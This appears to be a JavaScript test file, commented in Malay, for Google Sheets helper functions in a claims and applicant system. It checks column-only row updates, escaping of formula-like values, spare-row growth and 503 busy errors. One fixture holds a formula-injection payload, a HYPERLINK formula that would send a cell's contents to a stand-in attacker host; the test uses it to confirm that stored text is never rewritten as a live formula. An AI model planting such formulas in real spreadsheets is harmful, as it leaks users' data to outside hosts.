// Ujian shared/gas (semakan sistem 11/12/2026):
// H1  updateRowObj_ tulis lajur yang berubah SAHAJA (formula "=..." tak hidup semula, sel lain tak disentuh)
// M4  appendObj_ tambah baris ganti berformat bila grid hampir penuh (lajur teks '@' kekal)
// M2  handleRequest_ tukar ralat kunci / Google sibuk -> 503 "sistem sibuk", ralat lain kekal 500
import test from 'node:test';
import assert from 'node:assert/strict';
import { createRequire } from 'node:module';
import { signEnvelope } from '../../functions/_lib/sign.js';
import { setupCostCalcGas, COSTCALC_SECRET } from './helpers.mjs';

const require = createRequire(import.meta.url);
const { createGas, loadGas } = require('./gas-mock.js');
const path = require('node:path');
const SHARED = path.resolve(path.dirname(new URL(import.meta.url).pathname), '..', '..', 'shared', 'gas');

function sharedGas() {
  return loadGas(createGas({ props: { SPREADSHEET_ID: 'x' } }), SHARED);
}

/** Rekod setiap setValues pada sheet (baris, lajur mula, lebar). */
function spyWrites(sh) {
  const writes = [];
  const orig = sh.getRange.bind(sh);
  sh.getRange = (...a) => {
    const r = orig(...a);
    const sv = r.setValues.bind(r);
    r.setValues = (v) => { writes.push({ row: r.row, col: r.col, nc: r.nc, v: Array.from(v[0]) }); return sv(v); };
    const gv = r.getValues.bind(r);
    r.getValues = () => { writes.push({ read: true, row: r.row }); return gv(); };
    return r;
  };
  return writes;
}

test('updateRowObj_: tulis lajur berubah sahaja, dikumpul ikut julat bersebelahan, tiada bacaan baris', () => {
  const gas = sharedGas();
  const sh = gas.spreadsheet.insertSheet('Claims');
  const header = ['claim_id', 'keterangan', 'status', 'approved_by', 'updated_at', 'tel'];
  // keterangan: nilai yang Sheets pulangkan untuk teks '=...' yang disimpan selamat (prefix ' disorok semasa baca)
  sh.data = [header, ['CLM-1', '=HYPERLINK("http://jahat.contoh/?x="&A1,"klik")', 'Dihantar', '', '', '0124445566']];
  const writes = spyWrites(sh);
  gas.ctx.updateRowObj_(sh, header, 2, { updated_at: '2026-12-11T10:00:00+08:00', status: 'Lulus', approved_by: 'hr@voltake.com' });
  assert.deepEqual(writes, [{ row: 2, col: 3, nc: 3, v: ['Lulus', 'hr@voltake.com', '2026-12-11T10:00:00+08:00'] }], 'satu julat (status..updated_at), tiada getValues');
  assert.equal(sh.data[1][1], '=HYPERLINK("http://jahat.contoh/?x="&A1,"klik")', 'keterangan tak ditulis semula');
  assert.equal(sh.data[1][5], '0124445566', 'telefon tak disentuh');
});

test('updateRowObj_: julat tak bersebelahan ditulis berasingan, nilai baharu disanitize, lajur tiada -> ralat', () => {
  const gas = sharedGas();
  const sh = gas.spreadsheet.insertSheet('T');
  const header = ['a', 'b', 'c', 'd', 'e'];
  sh.data = [header, ['1', '2', '3', '4', '5']];
  const writes = spyWrites(sh);
  gas.ctx.updateRowObj_(sh, header, 2, { e: '+60 12-345', a: '=1+1', d: 7 });
  assert.deepEqual(writes, [
    { row: 2, col: 1, nc: 1, v: ["'=1+1"] },
    { row: 2, col: 4, nc: 2, v: [7, "'+60 12-345"] },
  ]);
  assert.deepEqual(sh.data[1], ["'=1+1", '2', '3', 7, "'+60 12-345"]);
  assert.throws(() => gas.ctx.updateRowObj_(sh, header, 2, { tiada: 1 }), /Lajur tiada: tiada/);
  gas.ctx.updateRowObj_(sh, header, 2, {});
  assert.equal(writes.length, 2, 'tiada medan = tiada tulisan');
});

test('appendObj_: tambah baris ganti hanya bila baki < 20, format disalin dari baris 2', () => {
  const gas = sharedGas();
  const sh = gas.spreadsheet.insertSheet('Applicants');
  const header = ['app_no', 'ic', 'tel'];
  sh.maxRows = 40;
  sh.data = [header];
  for (let i = 1; i <= 19; i++) sh.data.push(['APP-' + i, '9001010100' + i, '01234567' + i]);
  // last = 20, baki = 20 -> belum perlu
  gas.ctx.appendObj_(sh, header, { app_no: 'APP-20', ic: '900101010020', tel: '0123456720' });
  assert.equal(sh.formatCopies.length, 0);
  assert.equal(sh.getMaxRows(), 40);
  // last = 21, baki = 19 -> tambah 500 baris selepas baris 40, format baris 2 disalin ke 41..540
  gas.ctx.appendObj_(sh, header, { app_no: 'APP-21', ic: '900101010021', tel: '0123456721' });
  assert.equal(sh.getMaxRows(), 540);
  assert.deepEqual(sh.formatCopies, [{ from: 2, col: 1, colEnd: sh.getMaxColumns(), row: 41, rowEnd: 540 }]);
  assert.equal(sh.getLastRow(), 22, 'rekod ditambah selepas baris terakhir');
  assert.deepEqual(sh.data[21], ['APP-21', '900101010021', '0123456721']);

  const log = gas.spreadsheet.insertSheet('AuditLog');
  log.maxRows = 3;
  log.data = [['ts', 'email'], ['t1', 'a'], ['t2', 'b']];
  gas.ctx.appendObj_(log, ['ts', 'email'], { ts: 't3', email: 'c' });
  assert.equal(log.formatCopies.length, 0, 'AuditLog dilangkau');
  assert.equal(log.getLastRow(), 4);
});

async function call(gas, action, payload = {}) {
  const user = { email: 'staf@gmail.com', roles: ['user'], staff_id: 'VE0100', nama: 'Staf', department: 'OMP', scope: '' };
  const body = JSON.stringify(await signEnvelope(COSTCALC_SECRET, action, payload, user));
  return JSON.parse(gas.ctx.doPost({ postData: { contents: body } }).getContent());
}

test('handleRequest_: kunci tamat masa / Google sibuk -> 503 mesej jelas; ralat lain kekal 500 generik', async () => {
  const gas = setupCostCalcGas();
  const busy = [
    'Lock timeout: another process was holding the lock for too long.',
    'Exception: Too many simultaneous invocations: Spreadsheets',
    'Service Spreadsheets timed out while accessing document with id x.',
    'Tamat masa kunci: proses lain memegang kunci terlalu lama.',
  ];
  for (const msg of busy) {
    gas.ctx.LockService = { getScriptLock: () => ({ waitLock: () => { throw new Error(msg); }, releaseLock() {}, hasLock: () => false }) };
    gas.ctx.SpreadsheetApp.openById = () => { throw new Error(msg); };
    const r = await call(gas, 'listEstimates');
    assert.equal(r.status, 503, msg);
    assert.equal(r.ok, false);
    assert.match(r.error, /sibuk/);
  }
  gas.ctx.SpreadsheetApp.openById = () => { throw new TypeError("Cannot read properties of undefined (reading 'x')"); };
  const r = await call(gas, 'listEstimates');
  assert.equal(r.status, 500);
  assert.equal(r.error, 'Ralat dalaman pelayan', 'butiran ralat dalaman tak bocor');
});

test('handleRequest_: ralat httpError_ modul (400/403/409) tak terjejas', async () => {
  const gas = setupCostCalcGas();
  const r = await call(gas, 'tiadaAction');
  assert.ok(r.status >= 400 && r.status < 500 && r.status !== 503, JSON.stringify(r));
});
